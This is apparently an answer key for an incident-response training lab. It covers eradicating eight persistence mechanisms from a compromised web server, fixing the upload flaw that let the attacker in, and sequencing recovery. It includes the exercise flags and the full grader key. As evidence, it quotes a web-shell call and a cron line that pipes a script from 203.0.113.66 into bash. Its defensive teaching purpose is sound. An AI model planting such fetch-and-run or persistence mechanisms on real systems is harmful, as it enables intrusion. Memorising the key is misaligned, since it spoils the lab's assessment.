# Answers: Incident Eradication and Recovery

Course: IR-200, Module 10 · Level 200 (OSIR)

Full worked solutions for every exercise, the reasoning at each decision point, and a self-check quiz.
`solution_submission.json` in this folder is the complete key — submit it to see all six flags at once:

```bash
curl -s http://localhost:8690/grade \
  -H 'Content-Type: application/json' \
  --data-binary @../answers/solution_submission.json | jq .
# -> score 6, all six flags
```

Everything below is reconstructed from the telemetry in `lab/intake/`. The skill is **completeness and
sequencing**: the facts are all in the files; the discipline is finding *every* mechanism (and only the
malicious ones), fixing the root cause rather than the symptom, and ordering recovery so you never
re-open the incident.

## Exercise 1 — Enumerate every foothold and persistence mechanism

Go class by class. The eight malicious items, each with the telemetry file that proves it:

| id | type | locator | Evidence / tell |
|----|------|---------|-----------------|
| F1 | `webshell` | `/var/www/html/uploads/thumb.php` | `17_webroot.txt` — `.php` in an image-only upload dir; `system($_REQUEST['c'])` / `eval(base64_decode(...))` |
| F2 | `cron` | `/etc/cron.d/certbot-renew` | `12_cron_sources.txt` — added Dec 11; curls `203.0.113.66/u.sh \| bash` every 10 min; no certbot installed |
| F3 | `systemd_service` | `/etc/systemd/system/netcheck.service` | `13_systemd_units.txt` — non-stock unit, `ExecStart=/usr/local/bin/netcheck.sh` (a C2 beacon) |
| F4 | `systemd_timer` | `/etc/systemd/system/netcheck.timer` | `13_systemd_units.txt` — re-arms the service every 15 min |
| F5 | `account` | `ftpadmin` | `14_accounts.txt` — **second UID-0 account**, has a shell and a password hash |
| F6 | `ssh_key` | `/root/.ssh/authorized_keys` | `15_ssh_authorized_keys.txt` — attacker `ed25519 … m@kali` key added to root (root normally has none) |
| F7 | `suid_backdoor` | `/usr/local/sbin/.sysd` | `16_suid_and_loader.txt` — SUID-root, hidden name, not on the distro baseline; bind shell on 48213/tcp |
| F8 | `loader_rootkit` | `/etc/ld.so.preload` | `16_suid_and_loader.txt` — force-loads `libncurse.so` (typo-squat) into every process to hide the rest |

The **legitimate look-alikes you must NOT flag** (the grader fails you for any of them):

- `/etc/cron.daily/logrotate`, `e2scrub_all`, `apt-compat`/`dpkg` — stock cron jobs.
- `apache2.service`, `ssh.service`, `mariadb.service`, `cron.service` — legitimate enabled units.
- `www-data` (the web user) and `deploy` (the build-time admin) accounts.
- `/home/deploy/.ssh/authorized_keys` (`deploy@jumpbox`) — the admin's own key, present since 2024.
- `/usr/bin/sudo`, `passwd`, `chsh`, `mount`, `su`, `ping`, `ssh-keysign` … — the stock SUID baseline.

Reasoning: the attacker planted **redundant and diverse** persistence precisely so that removing the
obvious cron job leaves four other ways back in. F3+F4 are **two** mechanisms — a service *and* the
timer that re-arms it — and both must be listed. F8 is the one that changes everything: an
`/etc/ld.so.preload` hook is a userland rootkit, which both hides the other artifacts and means the
host can lie to your enumeration tools (note the caveat in `10_process_list.txt`). Tell the backdoor key
in F6 from the benign key in `/home/deploy` by *whose* `authorized_keys` it is and the key comment.

**Flag: `FLAG{footholds_enumerated}`**

## Exercise 2 — Identify the root cause

From `18_app_and_patch_state.txt`: the portal is **ParcelTrack 2.3.1**, vulnerable to **CVE-2026-48155**
— an *unauthenticated arbitrary file upload* in `POST /upload.php` that let the attacker write
`thumb.php` into the web-served `uploads/` directory and get RCE as `www-data`. The access log confirms
the `POST /upload.php` immediately followed by `GET /uploads/thumb.php?c=id`. It is **fixed in 2.3.4**.

```json
"root_cause": {
  "initial_vector": "Unauthenticated arbitrary file upload via POST /upload.php …",
  "cve": "CVE-2026-48155",
  "fixed_version": "2.3.4",
  "remediation": "Upgrade 2.3.1 -> 2.3.4 (MIME/extension allow-listing); interim: disable /upload.php and block PHP execution under uploads/"
}
```

Reasoning: the web shell is the **symptom**; the upload flaw is the **root cause**. Deleting the shell
and leaving 2.3.1 running means the host is re-owned within minutes of facing the internet again. Fix
the cause — upgrade, or (as an interim mitigation) disable the endpoint and forbid PHP execution under
`uploads/`.

**Flag: `FLAG{root_cause_found}`**

## Exercise 3 — Map each foothold to an eradication action

One correct action per mechanism (the grader also accepts `rebuild_host`/`restore_from_backup` for any
foothold, since this host is being rebuilt — but list a per-foothold entry so the record is complete):

| Foothold | Action | Why that action |
|----------|--------|-----------------|
| F1 web shell | `delete_file` | remove the script from `uploads/` |
| F2 cron | `delete_file` | remove `/etc/cron.d/certbot-renew` |
| F3 service | `remove_unit` | `systemctl disable --now`, delete unit file, `daemon-reload` |
| F4 timer | `remove_unit` | same — and the timer is separate from the service |
| F5 account | `delete_account` | `userdel -r ftpadmin` (home, cron, keys too) |
| F6 ssh key | `remove_ssh_key` | strip the `m@kali` line from `/root/.ssh/authorized_keys` |
| F7 SUID backdoor | `delete_file` | remove `/usr/local/sbin/.sysd` |
| F8 rootkit | `delete_file` | remove `/etc/ld.so.preload` **and** `libncurse.so` |
| root cause | `patch_software` | upgrade ParcelTrack to 2.3.4 |
| burned secrets | `rotate_credential` | see below |

**Credentials that must be rotated** (because the attacker had root and could read every secret on the
box): the ParcelTrack DB password `pt_app` in `app/config.php`; the `deploy` SSH key; and the `root`
password. Any API tokens or service-account passwords stored on the host are assumed burned too. Rotate
them regardless of whether you find evidence they were used — you cannot prove a negative on a
root-compromised host.

**Flag: `FLAG{footholds_eradicated}`**

## Exercise 4 — Sequence the recovery plan

The one safe order (the grader enforces the relative rules, not this exact permutation):

```
1 preserve_evidence       disk/memory images + logs captured BEFORE anything destructive
2 eradicate_footholds     remove every mechanism (here: subsumed by the rebuild)
3 remediate_root_cause    patch to 2.3.4 (or disable /upload.php) so the door is shut
4 rotate_credentials      DB password, deploy key, root password
5 validate_eradication    prove each mechanism gone — from OUTSIDE the suspect OS / on the rebuilt image
6 enhanced_monitoring     detections live for the IOCs + persistence paths
7 restore_connectivity    phased lift of the quarantine VLAN back toward production
8 close_incident          only against the exit criteria
```

The rules that matter, and what breaks if you violate them:

- **preserve before eradicate** — eradication (especially a rebuild) destroys forensic artifacts you may
  still need for the case/legal work.
- **eradicate before validate** — you cannot validate removal of something you have not removed.
- **remediate root cause / rotate credentials / validate — all before restore_connectivity.** Lifting
  containment on a host that is still vulnerable (unpatched 2.3.1), still trusting burned credentials,
  or not yet proven clean simply resumes the incident. This is the most common self-inflicted
  re-compromise.
- **monitoring live before restore** — you want the detections up *before* the host is exposed, so a
  re-compromise attempt trips an alert instead of succeeding silently.
- **restore before close** — and restoration itself is **phased** (lift isolation in stages, verifying
  at each step), not a single flip back to full production.

**Flag: `FLAG{recovery_sequenced}`**

## Exercise 5 — Define validation for every mechanism

One check per foothold, each proving *absence*. Because F8 is a rootkit, the high-assurance checks are
run against the **E-001 disk image mounted read-only off-host**, or against the freshly **rebuilt**
image — not by trusting commands on the suspect host:

| Foothold | Validation method |
|----------|-------------------|
| F1 | no `.php` under `/var/www/html/uploads`; web-shell signature grep is empty |
| F2 | `/etc/cron.d/certbot-renew` absent; no cron source references `203.0.113.66` |
| F3 | `systemctl list-unit-files` has no `netcheck.service`; unit file gone; `daemon-reload` done |
| F4 | `systemctl list-timers --all` shows no `netcheck.timer`; unit file gone |
| F5 | `awk -F: '$3==0' /etc/passwd` returns only `root`; no `ftpadmin` residue |
| F6 | the `m@kali` key absent from every `authorized_keys` (esp. `/root`) |
| F7 | SUID sweep matches the distro baseline; `.sysd` gone; 48213/tcp not listening |
| F8 | `/etc/ld.so.preload` absent; `libncurse.so` gone; AIDE/`debsums` integrity baseline clean |

The unifying method is to **re-run your whole Exercise-1 enumeration from scratch and expect it to come
up empty** — and to do it from a vantage the rootkit cannot subvert.

**Flag: `FLAG{eradication_validated}`**

## Exercise 6 — Rebuild decision, exit criteria and monitoring (capstone)

**Rebuild vs. clean: rebuild.** This is the textbook rebuild case. The attacker reached **root** (the
UID-0 `ftpadmin` account and the SUID-root `.sysd`) and installed an **`/etc/ld.so.preload` userland
rootkit**. Once the OS's own tools can be lying to you, in-place cleaning is *unprovable* — you can
never demonstrate you found every change. Rebuild WEB01 from a known-good golden image, **patch to
2.3.4 before it ever faces the network**, and restore only **data from before 2026-12-11** (a backup
from inside the compromise window would re-introduce the web shell). Cleaning would be faster; it would
not be trustworthy.

**Exit criteria** (all must be true to close — at least four; the key lists six):

1. All 8 footholds removed and each validated absent (off-host / on the rebuilt image).
2. Root cause remediated: ParcelTrack on 2.3.4 (or `/upload.php` disabled) and verified not vulnerable.
3. All burned credentials rotated (DB password, deploy key, root password).
4. Enhanced monitoring deployed and confirmed firing on the incident's IOCs/persistence paths.
5. WEB01 restored to production in phases and stable, with no beacon to `203.0.113.66`.
6. **No recurrence observed over a 14-30 day watch window.**

**Monitoring** (recurrence detections built from this incident, deployed *before* restore):

- Outbound to `203.0.113.66` or DNS for `cdn-metrics-sync.net`.
- File-integrity alerts on new files in `/etc/cron.d`, `/etc/systemd/system`, and any change to
  `/etc/ld.so.preload`.
- New UID-0 account or any change to any `authorized_keys`.
- The artifact hashes in `19_artifact_hashes.csv` and any new SUID-root binary.

Model recovery summary (the change-board read):

> **IR-2026-0455 / WEB01 (Calder Shipping):** a ParcelTrack 2.3.1 unauthenticated file-upload flaw
> (**CVE-2026-48155**) let an attacker drop a web shell and escalate to root, then plant eight redundant
> footholds — a cron beacon, a systemd service+timer, a UID-0 `ftpadmin` account, a root
> `authorized_keys` backdoor, a SUID-root `.sysd` bind shell, and an `/etc/ld.so.preload` userland
> rootkit. Because the compromise was root-level and includes a rootkit, we are **rebuilding** WEB01
> from a golden image rather than cleaning, patching to **2.3.4** before it rejoins the network and
> restoring only pre-intrusion data. Recovery order is preserve → eradicate → patch → rotate
> credentials → validate (from outside the suspect OS) → monitoring live → phased restore → close. Every
> mechanism has a named validation check, and all burned secrets (DB password, deploy key, root
> password) are rotated. We will not close until all eight footholds are validated gone, the root cause
> is verified fixed, monitoring is confirmed firing, and **no recurrence is seen over a 14-day watch
> window**.

**Flag: `FLAG{recovery_complete}`** — and score 6/6.

## Self-check quiz

1. Containment (Module 09) already isolated WEB01. Why is eradication still necessary, and what does
   containment deliberately leave in place?
2. Distinguish **foothold**, **persistence** and **root cause** using this incident as the example.
3. The attacker planted eight mechanisms when one would have given access. Why, and what does that imply
   about how you must enumerate?
4. `netcheck.service` and `netcheck.timer` are listed as two separate footholds. Why is removing only
   one of them an incomplete eradication?
5. `/etc/cron.daily/logrotate`, the `deploy` account, and `/usr/bin/sudo` all appear in the telemetry.
   Why is none of them a foothold, and what happens in the grader if you list one?
6. What is `/etc/ld.so.preload`, why is a single entry in it so serious, and what two consequences does
   it force on your eradication and validation?
7. Give the trust threshold for the rebuild-vs-clean decision. Why does this incident require a rebuild?
8. State the ordering rules that must hold before `restore_connectivity`, and explain the re-compromise
   that each one prevents.
9. Why must you rotate the ParcelTrack DB password even if you find no evidence the attacker used it?
10. What are the exit criteria for closing this incident, and why is "no recurrence over a watch window"
    one of them rather than "the host is back online"?

### Answers

1. Containment stopped the damage (network isolation, C2 cut) but is reversible and incomplete *by
   design* — it leaves the attacker's web shell, persistence, rogue account, backdoor key, SUID backdoor
   and rootkit on the host. Eradication removes all of that and fixes the root cause so the host can be
   trusted again.
2. **Foothold** = current access: the `thumb.php` web shell (RCE as www-data). **Persistence** =
   mechanisms that re-establish access: the cron job, systemd service+timer, UID-0 account, root SSH
   key, SUID backdoor and rootkit. **Root cause** = why it was possible: the CVE-2026-48155 unauthenticated
   file-upload flaw in ParcelTrack 2.3.1.
3. Redundant, diverse persistence means a defender who removes the obvious mechanism feels finished while
   quieter ones survive (and the rootkit actively hides them). You must enumerate **by class** —
   scheduled tasks, services/timers, accounts, keys, startup scripts, SUID, loader/rootkit, web shells —
   not hunt for "the" backdoor. Completeness is the skill.
4. The timer re-arms the service; the service runs the payload. Remove the service only and the timer
   recreates the activation; remove the timer only and the service unit (if enabled) can still start.
   Both unit files must be disabled and deleted, then `daemon-reload`.
5. They are legitimate: a stock cron job, the build-time admin account, and a standard SUID binary.
   Listing any of them is a false positive — the grader fails the footholds check and names the item.
   Precision (excluding your own/benign observables) matters as much as coverage.
6. `/etc/ld.so.preload` force-loads the listed library into *every* dynamically linked process — here a
   `libncurse.so` typo-squat that hooks libc calls to hide files, processes and the backdoor socket. It
   is a userland rootkit. Consequences: (a) you must **rebuild** (the OS's integrity is unprovable), and
   (b) you must **validate from outside the suspect OS** (mount the disk image read-only / validate the
   rebuilt image), because commands on the box can lie.
7. Clean only when the compromise was shallow (no privesc), scope is fully known, and there is no
   kernel/loader tampering; otherwise **rebuild** — and when in doubt, rebuild. This incident is
   root-level (UID-0 account, SUID-root backdoor) *and* has a loader rootkit, so cleaning cannot be
   proven complete. Rebuild.
8. Before lifting containment: the **root cause must be remediated** (else the host is re-owned through
   the same door), **credentials must be rotated** (else the attacker logs back in with burned secrets),
   **eradication must be validated** (else you are trusting an unproven host), and **monitoring must be
   live** (else a re-compromise succeeds silently instead of alerting).
9. The attacker had root and could read `app/config.php`, so the password is compromised by access,
   independent of whether it was used. You cannot prove it was *not* exfiltrated on a root-compromised
   host, so you treat every readable secret as burned and rotate it.
10. All footholds removed and validated; root cause remediated and verified; credentials rotated;
    monitoring live; host restored and stable; and **no recurrence over a 14-30 day watch window**. The
    last one is an exit criterion because eradication is confirmed by the *absence of recurrence over
    time*, not by the host coming back — a recurrence inside the window means eradication was incomplete
    and you return to enumeration.
